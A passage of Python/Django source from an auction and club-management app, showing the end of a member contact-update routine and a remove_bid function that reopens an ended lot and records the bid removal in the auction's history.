            changes.append(f"name to '{new_name}'")
            club_member.name = new_name
        if club_member.phone_number != new_phone:
            changes.append(f"phone to '{new_phone}'")
            club_member.phone_number = new_phone
        if club_member.address != new_address:
            changes.append(f"address to '{new_address}'")
            club_member.address = new_address
        if changes:
            club_member.save()
            ClubHistory.objects.create(
                club=club_member.club,
                user=acting_user,
                action=f"Contact info updated for {user.get_full_name()}: " + ", ".join(changes),
                applies_to="MEMBERS",
                member=club_member,
            )
            told.append(club_member.club.name)

    return told


def remove_bid(bid, by=None):
    """Take a bid back: the page's ``BidDelete`` and the palette's ``remove_bid`` share this, so the lot ends
    up the same whichever did it.

    ``by`` (the person removing it) writes the auction's history row; the palette writes its own.

    A lot that already ended (a buy-now, or bids closing before the auction) is reopened with no winner,
    and every bid row that bidder has on it goes, not just the highest. The palette used to delete only
    that one row, which left the bidder the winner at the removed price.
    """
    from datetime import timedelta

    from django.utils import timezone

    from auctions.models import Bid

    lot = bid.lot_number
    if lot.ended:
        lot.winner = None
        lot.auctiontos_winner = None
        lot.winning_price = None
        if lot.auction and lot.auction.date_end:
            lot.date_end = lot.auction.date_end
        else:
            lot.date_end = timezone.now() + timedelta(days=lot.lot_run_duration)
        lot.active = True
        lot.buy_now_used = False
        if lot.label_printed:
            lot.label_needs_reprinting = True
        lot.save()
    bid.delete()
    Bid.objects.exclude(is_deleted=True).filter(user=bid.user, lot_number=lot).update(is_deleted=True)
    if by is not None and lot.auction:
        lot.auction.create_history(
            applies_to="LOTS",
            action=f"Removed a bid on lot {lot.lot_number_display}",
            user=by,
            # buyer_struggles tells a bidder taking back their own bid from somebody else removing it.
            changed_fields={"bid": {"from": "bidder" if by == bid.user else "someone else", "to": "removed"}},
        )
    return lot
